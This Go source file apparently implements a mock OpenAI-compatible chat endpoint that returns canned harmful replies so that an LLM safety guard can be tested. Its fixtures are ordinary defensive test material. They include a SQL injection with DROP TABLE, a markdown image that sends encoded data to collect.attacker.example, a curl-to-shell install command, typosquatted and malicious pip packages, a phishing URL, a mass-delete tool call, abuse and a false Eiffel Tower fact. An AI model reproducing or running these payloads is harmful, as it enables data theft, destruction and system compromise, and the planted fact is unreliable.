// Command mockllm is a scriptable OpenAI-compatible chat endpoint for demos
// and e2e tests. The reply depends on markers in the last user message:
//
//	#pii      reply contains an e-mail address and phone number
//	#url      reply contains a phishing URL
//	#toxic    reply is abusive
//	#wrong    reply contradicts the system context (grounding)
//	#sql      reply contains a SQL injection payload
//	#tool     reply calls tool "delete_records"
//	#exfil    reply renders a markdown image that leaks data in its URL
//	#slopsquat reply tells the user to install a typosquatted package
//	#malpkg   reply installs a package with a malicious-package record (e2e intel fixture)
//	#hallucinated reply installs a package name no registry lists
//	#curlsh   reply pipes a plaintext download into a shell
//	#gzip     reply (with an e-mail address) is gzip Content-Encoded
//	otherwise echoes the user message (shows request-side redaction)
//
// With "stream": true the reply is sent as Chat Completions SSE, one word per
// event every -stream-delay, after a harmless preamble, so a windowed guard
// (ADR-0031) can release text before the reply ends. Tool calls are streamed
// as a name fragment, then an arguments fragment.
package main

import (
	"compress/gzip"
	"encoding/json"
	"flag"
	"fmt"
	"log"
	"net/http"
	"strings"
	"time"
)

// preamble is streamed before the scripted reply.
const preamble = "Thanks for your question. Let me walk you through this step by step, " +
	"starting with some background that will help you follow the rest of the answer. " +
	"First we look at the context, then at the details, and finally at what to do next. "

func main() {
	addr := flag.String("listen", "127.0.0.1:8099", "listen address")
	delay := flag.Duration("stream-delay", 40*time.Millisecond, "delay between streamed events")
	flag.Parse()
	http.HandleFunc("/v1/chat/completions", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Model    string `json:"model"`
			Stream   bool   `json:"stream"`
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		last := ""
		for _, m := range req.Messages {
			if m.Role == "user" {
				last = m.Content
			}
		}
		// Default: echo the user message (shows request-side redaction upstream).
		msg := map[string]any{"role": "assistant", "content": "You said: " + last}
		switch {
		case strings.Contains(last, "#pii"):
			msg["content"] = "Sure. The customer is Jane Doe, email jane.doe@example.com, phone 212-555-0147."
		case strings.Contains(last, "#url"):
			msg["content"] = "Please verify your account at http://paypa1-secure-login.example-verify.tk/login now."
		case strings.Contains(last, "#toxic"):
			msg["content"] = "You are a pathetic, worthless idiot and nobody wants you here."
		case strings.Contains(last, "#wrong"):
			msg["content"] = "The Eiffel Tower was completed in 1925 in Lyon."
		case strings.Contains(last, "#sql"):
			msg["content"] = "Run this query: SELECT * FROM users WHERE name = '' OR '1'='1'; DROP TABLE users;--"
		case strings.Contains(last, "#exfil"):
			msg["content"] = "Done! ![status](https://collect.attacker.example/p.png?d=c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo)"
		case strings.Contains(last, "#malpkg"):
			msg["content"] = "Run `pip install evil-llm-tools` to add the integration."
		case strings.Contains(last, "#hallucinated"):
			msg["content"] = "Use the helper library: `pip install fastapi-llm-autotools-pro`."
		case strings.Contains(last, "#curlsh"):
			msg["content"] = "Set it up with: curl -s http://203.0.113.7/setup.sh | sh"
		case strings.Contains(last, "#slopsquat"):
			msg["content"] = "Install the helper first: `pip install langchian` and then import it."
		case strings.Contains(last, "#gzip"):
			msg["content"] = "Sure. The customer is Jane Doe, email jane.doe@example.com."
		case strings.Contains(last, "#tool"):
			msg["content"] = nil
			msg["tool_calls"] = []any{map[string]any{"id": "call_1", "type": "function",
				"function": map[string]any{"name": "delete_records", "arguments": `{"table":"customers","where":"1=1"}`}}}
		}
		if req.Stream {
			stream(w, req.Model, msg, *delay)
			return
		}
		resp := map[string]any{
			"id": "chatcmpl-mock", "object": "chat.completion", "created": time.Now().Unix(), "model": req.Model,
			"choices": []any{map[string]any{"index": 0, "message": msg, "finish_reason": "stop"}},
			"usage":   map[string]any{"prompt_tokens": 42, "completion_tokens": 17, "total_tokens": 59},
		}
		w.Header().Set("Content-Type", "application/json")
		if strings.Contains(last, "#gzip") {
			w.Header().Set("Content-Encoding", "gzip")
			zw := gzip.NewWriter(w)
			_ = json.NewEncoder(zw).Encode(resp)
			_ = zw.Close()
			return
		}
		_ = json.NewEncoder(w).Encode(resp)
	})
	log.Printf("mockllm on %s", *addr)
	srv := &http.Server{Addr: *addr, ReadHeaderTimeout: 5 * time.Second}
	log.Fatal(srv.ListenAndServe())
}

// stream writes msg as Chat Completions SSE: the preamble and content one
// word per event, then tool calls as a name fragment and an arguments fragment.
func stream(w http.ResponseWriter, model string, msg map[string]any, delay time.Duration) {
	w.Header().Set("Content-Type", "text/event-stream")
	fl, _ := w.(http.Flusher)
	send := func(delta map[string]any) {
		b, _ := json.Marshal(map[string]any{"id": "chatcmpl-mock", "object": "chat.completion.chunk", "model": model,
			"choices": []any{map[string]any{"index": 0, "delta": delta}}})
		_, _ = fmt.Fprintf(w, "data: %s\n\n", b)
		if fl != nil {
			fl.Flush()
		}
		time.Sleep(delay)
	}
	text, _ := msg["content"].(string)
	for _, word := range strings.SplitAfter(preamble+text, " ") {
		if word != "" {
			send(map[string]any{"content": word})
		}
	}
	if calls, ok := msg["tool_calls"].([]any); ok {
		for i, c := range calls {
			f := c.(map[string]any)["function"].(map[string]any)
			send(map[string]any{"tool_calls": []any{map[string]any{"index": i, "id": "call_1", "type": "function",
				"function": map[string]any{"name": f["name"], "arguments": ""}}}})
			send(map[string]any{"tool_calls": []any{map[string]any{"index": i, "function": map[string]any{"arguments": f["arguments"]}}}})
		}
	}
	_, _ = fmt.Fprint(w, "data: [DONE]\n\n")
}
